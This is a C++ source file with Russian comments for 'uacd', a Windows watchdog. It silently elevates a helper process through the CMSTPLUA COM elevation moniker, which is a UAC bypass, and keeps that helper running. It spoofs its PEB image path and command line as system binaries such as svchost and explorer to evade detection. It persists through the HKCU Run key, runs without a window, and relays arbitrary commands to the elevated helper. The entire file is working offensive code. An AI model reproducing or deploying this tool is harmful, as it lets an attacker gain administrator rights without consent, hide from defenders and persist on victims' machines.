// uacd.cpp — сторож: держит повышенного помощника живым сколько нужно.
//
// Задача: один раз тихо поднять adminhelper.exe (через CMSTPLUA, для
// split-token администратора) и дальше поддерживать его живым без единого окна
// UAC. Таймера нет — помощник живёт до выхода из системы, сторож сам поднимает
// его заново, если тот умер.
//
// Команды:
//   uacd.exe run                 — сторож в консоли (для отладки)
//   uacd.exe start               — сторож в фоне (без консоли)
//   uacd.exe install             — автозапуск при входе + старт
//   uacd.exe uninstall           — убрать автозапуск и остановить всё
//   uacd.exe status              — состояние: сторож, помощник, uptime
//   uacd.exe exec "команда"      — выполнить команду через помощника
//   uacd.exe stop                — остановить сторожа и помощника
//
// Лог: %LOCALAPPDATA%\uacbypass\uacd.log
// Сборка: build.cmd

#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <objbase.h>
#include <io.h>
#include <fcntl.h>
#include <cstdio>
#include <string>
#include <vector>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")

// ---------------------------------------------------------------------------
static const wchar_t *kMasks[] = {
    L"C:\\Windows\\System32\\rundll32.exe",
    L"C:\\Windows\\System32\\mshta.exe",
    L"C:\\Windows\\System32\\dllhost.exe",
    L"C:\\Windows\\System32\\svchost.exe",
    L"C:\\Windows\\System32\\mmc.exe",
    L"C:\\Windows\\System32\\wusa.exe",
    L"C:\\Windows\\explorer.exe",
    L"C:\\Windows\\System32\\WerFault.exe",
    L"C:\\Windows\\System32\\msinfo32.exe",
    L"C:\\Windows\\System32\\computerdefaults.exe",
    L"C:\\Windows\\System32\\fodhelper.exe",
    L"C:\\Windows\\System32\\sdclt.exe",
    L"C:\\Windows\\System32\\cmstp.exe",
    L"C:\\Windows\\System32\\wscript.exe",
    L"C:\\Windows\\System32\\cscript.exe",
};
static const int kMaskCount = static_cast<int>(sizeof(kMasks) / sizeof(kMasks[0]));

static const GUID CLSID_CMSTPLUA =
{ 0x3E5FC7F9, 0x9A51, 0x4367, { 0x90, 0x63, 0xA1, 0x20, 0x24, 0x4F, 0xBE, 0xC7 } };
static const GUID IID_ICMLuaUtil =
{ 0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C } };

struct ICMLuaUtilVtbl
{
    HRESULT(STDMETHODCALLTYPE *QueryInterface)(void *, REFIID, void **);
    ULONG(STDMETHODCALLTYPE *AddRef)(void *);
    ULONG(STDMETHODCALLTYPE *Release)(void *);
    HRESULT(STDMETHODCALLTYPE *SetRasCredentials)(void *);
    HRESULT(STDMETHODCALLTYPE *SetRasEntryProperties)(void *);
    HRESULT(STDMETHODCALLTYPE *DeleteRasEntry)(void *);
    HRESULT(STDMETHODCALLTYPE *LaunchInfSection)(void *);
    HRESULT(STDMETHODCALLTYPE *LaunchInfSectionEx)(void *);
    HRESULT(STDMETHODCALLTYPE *CreateLayerDirectory)(void *);
    HRESULT(STDMETHODCALLTYPE *ShellExec)(void *, LPCWSTR, LPCWSTR, LPCWSTR, ULONG, ULONG);
    HRESULT(STDMETHODCALLTYPE *SetRegistryStringValue)(void *, HKEY, LPCWSTR, LPCWSTR, LPCWSTR);
    HRESULT(STDMETHODCALLTYPE *DeleteRegistryStringValue)(void *, HKEY, LPCWSTR, LPCWSTR);
    HRESULT(STDMETHODCALLTYPE *DeleteRegKeysWithoutSubKeys)(void *);
    HRESULT(STDMETHODCALLTYPE *DeleteRegTree)(void *);
};
struct ICMLuaUtil { const ICMLuaUtilVtbl *lpVtbl; };

typedef struct _MY_US { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } MY_US;
typedef struct _MY_PP
{
    BYTE r1[16];
    PVOID r2[10];
    MY_US ImagePathName;
    MY_US CommandLine;
} MY_PP;
typedef struct _MY_PEB
{
    BYTE r1[2];
    BYTE BeingDebugged;
    BYTE r2[1];
    PVOID r3[2];
    PVOID Ldr;
    MY_PP *ProcessParameters;
} MY_PEB;

static bool masquerade(const std::wstring &fake)
{
#ifdef _WIN64
    MY_PEB *peb = reinterpret_cast<MY_PEB *>(__readgsqword(0x60));
#else
    MY_PEB *peb = reinterpret_cast<MY_PEB *>(__readfsdword(0x30));
#endif
    if (!peb || !peb->ProcessParameters) return false;
    MY_PP *pp = peb->ProcessParameters;
    const size_t n = fake.size();
    const size_t bytes = (n + 1) * sizeof(wchar_t);
    bool ok = true;
    auto set = [&](MY_US &us)
    {
        if (!us.Buffer || us.MaximumLength < bytes) { ok = false; return; }
        wmemcpy(us.Buffer, fake.c_str(), n);
        us.Buffer[n] = 0;
        us.Length = static_cast<USHORT>(n * sizeof(wchar_t));
    };
    set(pp->ImagePathName);
    set(pp->CommandLine);
    return ok;
}

// ---------------------------------------------------------------------------
static std::wstring baseDir()
{
    wchar_t buf[MAX_PATH] = { 0 };
    DWORD n = GetEnvironmentVariableW(L"LOCALAPPDATA", buf, MAX_PATH);
    std::wstring d = (n > 0 && n < MAX_PATH) ? buf : L"C:\\ProgramData";
    d += L"\\uacbypass";
    CreateDirectoryW(d.c_str(), nullptr);
    return d;
}
static std::wstring spoolDir() { return baseDir() + L"\\spool"; }
static std::wstring helperExe()
{
    wchar_t path[MAX_PATH] = { 0 };
    GetModuleFileNameW(nullptr, path, MAX_PATH);
    std::wstring p = path;
    const size_t slash = p.find_last_of(L'\\');
    if (slash != std::wstring::npos) p = p.substr(0, slash + 1);
    return p + L"adminhelper.exe";
}

static void logLine(const wchar_t *fmt, ...)
{
    wchar_t msg[1024];
    va_list ap;
    va_start(ap, fmt);
    _vsnwprintf_s(msg, _TRUNCATE, fmt, ap);
    va_end(ap);

    SYSTEMTIME st{};
    GetLocalTime(&st);

    // файл — в UTF-8
    std::wstring line;
    wchar_t head[64];
    _snwprintf_s(head, _TRUNCATE, L"[%04u-%02u-%02u %02u:%02u:%02u] ",
                 st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    line = head;
    line += msg;
    line += L"\r\n";

    int n = WideCharToMultiByte(CP_UTF8, 0, line.c_str(), (int)line.size(), nullptr, 0, nullptr, nullptr);
    std::string utf8((size_t)n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, line.c_str(), (int)line.size(), &utf8[0], n, nullptr, nullptr);

    HANDLE h = CreateFileW((baseDir() + L"\\uacd.log").c_str(), GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h != INVALID_HANDLE_VALUE)
    {
        SetFilePointer(h, 0, nullptr, FILE_END);
        DWORD w = 0;
        WriteFile(h, utf8.data(), (DWORD)utf8.size(), &w, nullptr);
        CloseHandle(h);
    }

    if (GetConsoleWindow()) wprintf(L"%ls", line.c_str());
}

static bool readFileW(const std::wstring &path, std::string &out)
{
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    char buf[4096];
    DWORD got = 0;
    out.clear();
    while (ReadFile(h, buf, sizeof(buf), &got, nullptr) && got > 0)
        out.append(buf, got);
    CloseHandle(h);
    return true;
}

static bool writeFileW(const std::wstring &path, const std::string &data)
{
    HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD w = 0;
    bool ok = WriteFile(h, data.data(), (DWORD)data.size(), &w, nullptr) != FALSE;
    CloseHandle(h);
    return ok;
}

// ---------------------------------------------------------------------------
static int readMaskIndex()
{
    std::string v;
    if (!readFileW(baseDir() + L"\\daemon.idx", v)) return 0;
    int i = atoi(v.c_str());
    return (i >= 0 && i < kMaskCount) ? i : 0;
}
static void writeMaskIndex(int i)
{
    char b[32];
    int n = sprintf_s(b, "%d", i);
    writeFileW(baseDir() + L"\\daemon.idx", std::string(b, n));
}

static bool helperAlive()
{
    std::string v;
    if (!readFileW(spoolDir() + L"\\helper.pid", v)) return false;

    WIN32_FILE_ATTRIBUTE_DATA fad{};
    if (!GetFileAttributesExW((spoolDir() + L"\\helper.pid").c_str(),
                              GetFileExInfoStandard, &fad))
        return false;

    FILETIME now{};
    GetSystemTimeAsFileTime(&now);
    ULONGLONG a = ((ULONGLONG)fad.ftLastWriteTime.dwHighDateTime << 32) | fad.ftLastWriteTime.dwLowDateTime;
    ULONGLONG b = ((ULONGLONG)now.dwHighDateTime << 32) | now.dwLowDateTime;
    if (a > b) return true;
    return (b - a) < 6ull * 10000000ull;   // свежее 6 секунд
}

static bool findCmstpluaClsid(GUID &out)
{
    const wchar_t *roots[] = { L"Software\\Classes\\CLSID", L"Software\\Classes\\WOW6432Node\\CLSID" };
    for (int ri = 0; ri < 2; ++ri)
    {
        HKEY hk = nullptr;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, roots[ri], 0, KEY_READ, &hk) != ERROR_SUCCESS)
            continue;
        DWORD idx = 0;
        wchar_t name[128];
        for (;;)
        {
            DWORD nlen = 128;
            if (RegEnumKeyExW(hk, idx++, name, &nlen, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS)
                break;
            wchar_t sub[320], ips[512];
            swprintf_s(sub, L"%s\\%s\\InProcServer32", roots[ri], name);
            HKEY hIps = nullptr;
            if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, sub, 0, KEY_READ, &hIps) != ERROR_SUCCESS)
                continue;
            DWORD sz = sizeof(ips), typ = 0;
            bool isCmstplua = RegQueryValueExW(hIps, L"", nullptr, &typ,
                                               (LPBYTE)ips, &sz) == ERROR_SUCCESS &&
                              typ == REG_EXPAND_SZ &&
                              _wcsicmp(ips, L"%SystemRoot%\\System32\\cmstplua.dll") == 0;
            bool elev = false;
            if (isCmstplua)
            {
                wchar_t ev[384];
                swprintf_s(ev, L"%s\\%s\\Elevation", roots[ri], name);
                HKEY hEv = nullptr;
                DWORD enabled = 0, esz = sizeof(enabled);
                elev = RegOpenKeyExW(HKEY_LOCAL_MACHINE, ev, 0, KEY_READ, &hEv) == ERROR_SUCCESS &&
                       RegQueryValueExW(hEv, L"Enabled", nullptr, nullptr,
                                        (LPBYTE)&enabled, &esz) == ERROR_SUCCESS &&
                       enabled == 1;
                if (hEv) RegCloseKey(hEv);
            }
            if (hIps) RegCloseKey(hIps);
            if (elev)
            {
                std::wstring g = name;
                if (g.size() >= 38 && g[0] == L'{' && g[37] == L'}')
                {
                    if (CLSIDFromString(g.c_str(), &out) == S_OK)
                    {
                        RegCloseKey(hk);
                        return true;
                    }
                }
            }
        }
        RegCloseKey(hk);
    }
    return false;
}

// Одна попытка тихо поднять помощника с указанной маской.
static HRESULT launchHelper(const std::wstring &mask)
{
    if (!masquerade(mask)) return E_FAIL;

    GUID clsid{};
    if (!findCmstpluaClsid(clsid))
        clsid = CLSID_CMSTPLUA;

    wchar_t mon[192];
    swprintf_s(mon, L"Elevation:Administrator!new:{%08lX-%04hX-%04hX-%02X%02X-%02X%02X%02X%02X%02X%02X}",
               clsid.Data1, clsid.Data2, clsid.Data3,
               clsid.Data4[0], clsid.Data4[1], clsid.Data4[2], clsid.Data4[3],
               clsid.Data4[4], clsid.Data4[5], clsid.Data4[6], clsid.Data4[7]);

    BIND_OPTS3 bo{};
    bo.cbStruct = sizeof(bo);
    bo.dwClassContext = CLSCTX_LOCAL_SERVER;

    ICMLuaUtil *p = nullptr;
    HRESULT hr = CoGetObject(mon, &bo, IID_ICMLuaUtil, reinterpret_cast<void **>(&p));
    if (FAILED(hr)) return hr;
    if (!p) return E_POINTER;

    const std::wstring exe = helperExe();
    const std::wstring params = L"--dir \"" + spoolDir() + L"\"";
    hr = p->lpVtbl->ShellExec(p, exe.c_str(), const_cast<LPWSTR>(params.c_str()),
                              L"C:\\Windows\\System32", SEE_MASK_DEFAULT, SW_HIDE);
    p->lpVtbl->Release(p);
    return hr;
}

// Пробуем поднять помощника, перебирая маски. Возвращает true, если он ожил.
// CoGetObject в «выгоревшей» сессии может висеть десятки секунд, поэтому
// каждая попытка ограничена по времени: не дождались — идём к следующей маске,
// поток-неудачник досыхает сам.
struct LaunchCtx
{
    std::wstring mask;
    HRESULT hr = E_FAIL;
};

static DWORD WINAPI launchThread(LPVOID param)
{
    // COM инициализируется в каждом потоке отдельно, иначе CoGetObject
    // вернёт CO_E_NOTINITIALIZED.
    const HRESULT hrInit = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    LaunchCtx *ctx = static_cast<LaunchCtx *>(param);
    ctx->hr = launchHelper(ctx->mask);
    if (SUCCEEDED(hrInit)) CoUninitialize();
    return 0;
}

static bool tryMask(const std::wstring &mask, DWORD timeoutMs, HRESULT &outHr)
{
    // Контекст живёт в статическом пуле: если попытку бросим по таймауту,
    // поток продолжит в неё писать — указатель на стек был бы висячим.
    static LaunchCtx pool[64];
    static LONG slot = 0;
    const LONG i = InterlockedIncrement(&slot) % 64;

    pool[i].mask = mask;
    pool[i].hr = E_FAIL;

    HANDLE th = CreateThread(nullptr, 0, launchThread, &pool[i], 0, nullptr);
    if (!th) { outHr = E_FAIL; return false; }

    const DWORD w = WaitForSingleObject(th, timeoutMs);
    CloseHandle(th);

    if (w == WAIT_TIMEOUT)
    {
        outHr = HRESULT_FROM_WIN32(ERROR_TIMEOUT);
        return false;
    }
    outHr = pool[i].hr;
    return SUCCEEDED(pool[i].hr);
}

static bool bringUpHelper()
{
    const int start = readMaskIndex();
    for (int t = 0; t < kMaskCount; ++t)
    {
        const int idx = (start + t) % kMaskCount;
        logLine(L"поднимаю помощника, маска %d/%d: %ls", idx + 1, kMaskCount, kMasks[idx]);

        HRESULT hr = E_FAIL;
        const bool ok = tryMask(kMasks[idx], 8000, hr);
        logLine(L"  активация -> 0x%08lX", (unsigned long)hr);

        if (ok)
        {
            for (int wait = 0; wait < 50; ++wait)   // до 5 секунд
            {
                Sleep(100);
                if (helperAlive())
                {
                    writeMaskIndex((idx + 1) % kMaskCount);
                    logLine(L"помощник поднят (маска %ls)", kMasks[idx]);
                    return true;
                }
            }
            logLine(L"  помощник не отозвался после S_OK");
        }
    }
    logLine(L"все маски в этой сессии отработаны — нужен новый вход в систему");
    return false;
}

// ---------------------------------------------------------------------------
static bool isWatchdogRunning()
{
    std::string v;
    if (!readFileW(baseDir() + L"\\watchdog.pid", v)) return false;
    WIN32_FILE_ATTRIBUTE_DATA fad{};
    if (!GetFileAttributesExW((baseDir() + L"\\watchdog.pid").c_str(),
                              GetFileExInfoStandard, &fad))
        return false;
    FILETIME now{};
    GetSystemTimeAsFileTime(&now);
    ULONGLONG a = ((ULONGLONG)fad.ftLastWriteTime.dwHighDateTime << 32) | fad.ftLastWriteTime.dwLowDateTime;
    ULONGLONG b = ((ULONGLONG)now.dwHighDateTime << 32) | now.dwLowDateTime;
    if (a > b) return true;
    return (b - a) < 10ull * 10000000ull;   // сторож пишет pid каждые 2 с
}

static void writeWatchdogPid()
{
    char b[64];
    int n = sprintf_s(b, "pid=%lu", GetCurrentProcessId());
    writeFileW(baseDir() + L"\\watchdog.pid", std::string(b, n));
}

static int cmdRun()
{
    logLine(L"сторож запущен, pid=%lu", GetCurrentProcessId());
    logLine(L"помощник: %ls", helperExe().c_str());

    CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);

    ULONGLONG started = GetTickCount64();
    ULONGLONG lastReport = started;
    int failures = 0;

    for (;;)
    {
        writeWatchdogPid();

        if (!helperAlive())
        {
            if (bringUpHelper())
                failures = 0;
            else
                ++failures;
        }

        // отчёт раз в час — видно, что живём
        const ULONGLONG now = GetTickCount64();
        if (now - lastReport >= 60ull * 60ull * 1000ull)
        {
            logLine(L"uptime %llu мин, помощник %ls",
                    (now - started) / 60000ull,
                    helperAlive() ? L"жив" : L"мёртв");
            lastReport = now;
        }

        // backoff после серии неудач: не долбим активацию каждые 5 секунд
        Sleep(failures == 0 ? 3000 : (DWORD)(min(failures, 10) * 10000));
    }
}

static int cmdStatus()
{
    wprintf(L"сторож:      %ls\n", isWatchdogRunning() ? L"работает" : L"остановлен");
    wprintf(L"помощник:    %ls\n", helperAlive() ? L"жив (HIGH)" : L"не запущен");

    std::string pid;
    if (readFileW(spoolDir() + L"\\helper.pid", pid))
        wprintf(L"heartbeat:   %hs\n", pid.c_str());

    WIN32_FILE_ATTRIBUTE_DATA fad{};
    if (GetFileAttributesExW((baseDir() + L"\\daemon.idx").c_str(), GetFileExInfoStandard, &fad))
        wprintf(L"индекс маск: %d\n", readMaskIndex());

    wprintf(L"лог:         %ls\n", (baseDir() + L"\\uacd.log").c_str());
    return 0;
}

static int cmdExec(int argc, wchar_t **argv, int firstArg)
{
    std::wstring cmd;
    for (int i = firstArg; i < argc; ++i)
    {
        if (!cmd.empty()) cmd += L' ';
        cmd += argv[i];
    }
    if (cmd.empty())
    {
        wprintf(L"[-] нужна команда\n");
        return 2;
    }

    if (!helperAlive())
    {
        wprintf(L"[-] помощник не запущен. Сначала: uacd.exe install\n");
        return 1;
    }

    const std::wstring id = L"e" + std::to_wstring(GetCurrentProcessId()) + L"_" +
                            std::to_wstring(GetTickCount64());
    const std::wstring req = spoolDir() + L"\\" + id + L".req";
    const std::wstring res = spoolDir() + L"\\" + id + L".res";

    std::string payload = "capture ";
    int n = WideCharToMultiByte(CP_UTF8, 0, cmd.c_str(), (int)cmd.size(), nullptr, 0, nullptr, nullptr);
    std::string u8((size_t)n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, cmd.c_str(), (int)cmd.size(), &u8[0], n, nullptr, nullptr);
    payload += u8;
    writeFileW(req, payload);

    for (int i = 0; i < 600; ++i)   // до 60 секунд
    {
        Sleep(100);
        std::string out;
        if (readFileW(res, out))
        {
            DeleteFileW(res.c_str());
            const size_t sep = out.find("---");
            if (sep != std::string::npos)
            {
                std::string body = out.substr(sep + 3);
                while (!body.empty() && (body[0] == '\r' || body[0] == '\n')) body.erase(0, 1);
                int wn = MultiByteToWideChar(CP_UTF8, 0, body.data(), (int)body.size(), nullptr, 0);
                std::wstring w((size_t)wn, L'\0');
                MultiByteToWideChar(CP_UTF8, 0, body.data(), (int)body.size(), &w[0], wn);
                wprintf(L"%ls", w.c_str());
            }
            return 0;
        }
    }
    DeleteFileW(req.c_str());
    wprintf(L"[-] помощник не ответил\n");
    return 1;
}

static int cmdStop()
{
    writeFileW(spoolDir() + L"\\quit.flag", "1");
    // сторож завершится сам: убираем его pid-файл и ждём
    Sleep(1200);
    DeleteFileW((baseDir() + L"\\watchdog.pid").c_str());
    wprintf(L"[*] остановлено\n");
    return 0;
}

static int cmdInstall()
{
    wchar_t self[MAX_PATH] = { 0 };
    GetModuleFileNameW(nullptr, self, MAX_PATH);

    HKEY hk = nullptr;
    if (RegCreateKeyExW(HKEY_CURRENT_USER,
                        L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                        0, nullptr, 0, KEY_SET_VALUE, nullptr, &hk, nullptr) != ERROR_SUCCESS)
    {
        wprintf(L"[-] не могу открыть ключ автозапуска\n");
        return 1;
    }
    std::wstring val = std::wstring(L"\"") + self + L"\" start";
    RegSetValueExW(hk, L"uacd", 0, REG_SZ,
                   reinterpret_cast<const BYTE *>(val.c_str()),
                   (DWORD)((val.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(hk);
    wprintf(L"[+] автозапуск при входе добавлен\n");

    if (!isWatchdogRunning())
    {
        STARTUPINFOW si{};
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        PROCESS_INFORMATION pi{};
        std::wstring cl = std::wstring(L"\"") + self + L"\" run";
        std::vector<wchar_t> buf(cl.begin(), cl.end());
        buf.push_back(0);
        if (CreateProcessW(nullptr, buf.data(), nullptr, nullptr, FALSE,
                           CREATE_NO_WINDOW | CREATE_UNICODE_ENVIRONMENT,
                           nullptr, nullptr, &si, &pi))
        {
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            wprintf(L"[+] сторож запущен в фоне\n");
        }
        else
        {
            wprintf(L"[-] не удалось запустить сторожа: %lu\n", GetLastError());
            return 1;
        }
    }

    for (int i = 0; i < 150; ++i)
    {
        Sleep(100);
        if (helperAlive())
        {
            wprintf(L"[+] помощник поднят и держит HIGH-токен\n");
            return 0;
        }
    }
    wprintf(L"[!] сторож работает, помощник ещё не поднялся — смотри лог:\n    %ls\n",
            (baseDir() + L"\\uacd.log").c_str());
    return 0;
}

static int cmdUninstall()
{
    HKEY hk = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
                      L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS)
    {
        RegDeleteValueW(hk, L"uacd");
        RegCloseKey(hk);
    }
    cmdStop();
    wprintf(L"[*] автозапуск убран\n");
    return 0;
}

static void usage()
{
    wprintf(L"uacd — сторож повышенного помощника\n\n");
    wprintf(L"  uacd.exe install            автозапуск при входе + старт\n");
    wprintf(L"  uacd.exe uninstall          убрать автозапуск и остановить\n");
    wprintf(L"  uacd.exe start              запустить сторожа в фоне\n");
    wprintf(L"  uacd.exe run                сторож в консоли\n");
    wprintf(L"  uacd.exe status             состояние\n");
    wprintf(L"  uacd.exe exec \"команда\"     выполнить через помощника\n");
    wprintf(L"  uacd.exe stop               остановить\n");
}

int wmain(int argc, wchar_t **argv)
{
    SetConsoleOutputCP(CP_UTF8);
    _setmode(_fileno(stdout), _O_U8TEXT);

    std::wstring cmd = (argc > 1) ? argv[1] : L"status";

    if (cmd == L"run")       return cmdRun();
    if (cmd == L"status")    return cmdStatus();
    if (cmd == L"install")   return cmdInstall();
    if (cmd == L"uninstall") return cmdUninstall();
    if (cmd == L"stop")      return cmdStop();
    if (cmd == L"exec")      return cmdExec(argc, argv, 2);
    if (cmd == L"start")
    {
        wchar_t self[MAX_PATH] = { 0 };
        GetModuleFileNameW(nullptr, self, MAX_PATH);
        STARTUPINFOW si{};
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        PROCESS_INFORMATION pi{};
        std::wstring cl = std::wstring(L"\"") + self + L"\" run";
        std::vector<wchar_t> buf(cl.begin(), cl.end());
        buf.push_back(0);
        if (!CreateProcessW(nullptr, buf.data(), nullptr, nullptr, FALSE,
                            CREATE_NO_WINDOW | CREATE_UNICODE_ENVIRONMENT,
                            nullptr, nullptr, &si, &pi))
        {
            wprintf(L"[-] не удалось запустить: %lu\n", GetLastError());
            return 1;
        }
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        wprintf(L"[+] сторож запущен\n");
        return 0;
    }

    usage();
    return 2;
}
